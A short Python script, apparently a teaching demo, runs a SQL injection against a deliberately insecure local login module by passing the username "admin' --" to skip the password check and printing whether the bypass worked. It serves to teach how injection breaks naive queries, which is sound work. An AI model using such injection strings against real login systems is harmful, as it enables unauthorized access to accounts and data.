
# Demonstrate SQL Injection attack
from insecure_login import setup_db, login

if __name__ == "__main__":
    setup_db()
    evil_user = "admin' --"
    success = login(evil_user, "irrelevant")
    print("Bypass success?", success)
